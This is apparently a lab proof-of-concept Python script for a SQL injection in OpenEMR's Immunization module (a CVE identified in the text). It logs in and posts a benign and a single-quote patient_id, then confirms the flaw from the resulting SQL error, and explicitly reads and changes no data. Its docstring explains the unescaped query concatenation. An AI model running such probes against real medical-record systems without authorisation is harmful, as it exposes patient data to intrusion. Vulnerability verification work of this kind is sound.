#!/usr/bin/env python3
"""
CVE-2026-23627 - OpenEMR < 8.0.0 Immunization module SQL injection (read/confirm only)

The Zend Immunization module's ImmunizationController concatenates each comma-split POST
`patient_id` value directly into SQL (p.pid = ('<val>') or p.fname like ('%<val>%') ...) with
NO escaping (contrast: $query_codes is passed through add_escape_custom). A single quote in
patient_id therefore breaks into the query -> SQL injection (CWE-89).

Read/confirm only, error-based differential (no data read or changed): a benign numeric
patient_id returns a normal result page, while patient_id containing a single quote triggers a
SQL syntax error, proving the value reaches SQL unescaped.

Two-phase session login; Immunization zend module enabled.

CORRECTION NOTES (this revision has NOT been run against the lab):
  * Bug fixed: src/correct_poc.py runs PoCs with short flags (-t/-u/-P/-f), but this file
    only defined the long ones. parse_known_args() silently dropped the short flags, so the
    caller's target and user were ignored and the defaults (lowpriv on 8087) were used.
    The short aliases are now accepted, and ignored arguments are reported by count.
  * Not established: why lowpriv was rejected on 8087. Stage 0 logged a successful lowpriv
    login there, so if login still fails with the right target and user, AMENDER_PASSWORD
    probably differs from the value used at provisioning. Re-run src/stage0.py --port 8087
    with the current AMENDER_PASSWORD; that cannot be fixed in this file.
  * The CVE config specifies the "clinician" identity: pass --user clinician to match it.
  * src/run_poc.py also requires the config's confirm_pattern ("SQL Statement failed") in
    this output. The server's error excerpt is printed for that; the pattern is deliberately
    not hardcoded. If this prints CONFIRMED but M1 says FAIL, confirm_pattern in
    data/cve_2026_23627.json (an auto-built config) does not match the real error text.
"""
import argparse, html, os, re, sys
import requests
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _amender_lib import session_login, get_csrf

EP = "/interface/modules/zend_modules/public/immunization"
ERRMARK = ("sql statement failed", "you have an error", "sql syntax", "query failed",
           "sqlstate", "exception")


def to_text(body):
    """Collapse an HTML response to plain text."""
    body = re.sub(r"(?is)<(script|style)\b.*?</\1>", " ", body)
    return " ".join(html.unescape(re.sub(r"<[^>]+>", " ", body)).split())


def error_excerpt(body, width=200):
    """Return the server's own error text around the first marker found, or ''."""
    for text in (to_text(body), " ".join(body.split())):
        low = text.lower()
        for m in ERRMARK:
            i = low.find(m)
            if i >= 0:
                return text[max(0, i - 20):i + width]
    return ""


def explain_login_failure(target, site, user):
    """Say whether the target was unreachable or the login itself was rejected."""
    try:
        r = requests.get(target + "/interface/login/login.php", params={"site": site},
                         timeout=20, verify=False)
    except requests.RequestException as exc:
        print(f"[debug] target {target} unreachable ({type(exc).__name__}); check --target")
        return
    print(f"[debug] target {target} reachable (login page http {r.status_code}); login as "
          f"'{user}' did not complete - check --user and AMENDER_PASSWORD/--password "
          f"(AMENDER_PASSWORD set: {bool(os.environ.get('AMENDER_PASSWORD'))})")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", default="http://127.0.0.1:8087")
    ap.add_argument("-u", "--user", default="lowpriv")
    ap.add_argument("-P", "--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("-f", "--probe-file", dest="probe_file", default="")
    a, unknown = ap.parse_known_args()
    if unknown:
        # Count only: an unrecognized argument could contain a credential.
        print(f"[debug] ignored {len(unknown)} unrecognized argument(s)")
    a.target = a.target.rstrip("/")
    sess = session_login(a.target, a.site, a.user, a.password)
    if sess is None:
        explain_login_failure(a.target, a.site, a.user)
        print("[-] login failed"); return 2
    tok = get_csrf(sess, a.target, a.site)

    def post(pid):
        r = sess.post(a.target + EP, data={"patient_id": pid, "csrf_token_form": tok},
                      timeout=40, verify=False)
        return r.status_code, r.text

    b_sc, b_body = post("1")
    i_sc, i_body = post("1'")
    benign_ok = not any(m in b_body.lower() for m in ERRMARK)
    inj_err = any(m in i_body.lower() for m in ERRMARK)
    print(f"[proof] patient_id=1 -> http {b_sc} (sql_error={not benign_ok}); "
          f"patient_id=1' -> http {i_sc} (sql_error={inj_err})")
    if benign_ok and inj_err:
        print(f"[proof] server error: {error_excerpt(i_body)}")
        print("[+] CVE-2026-23627 CONFIRMED - a single quote in patient_id triggered a SQL error "
              "(value concatenated into the query unescaped). No data read or changed.")
        return 0
    print(f"[debug] csrf_found={bool(tok)} benign_len={len(b_body)} injected_len={len(i_body)}")
    if not benign_ok:
        print(f"[debug] benign error: {error_excerpt(b_body)}")
    else:
        print(f"[debug] injected response: {to_text(i_body)[:200]}")
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
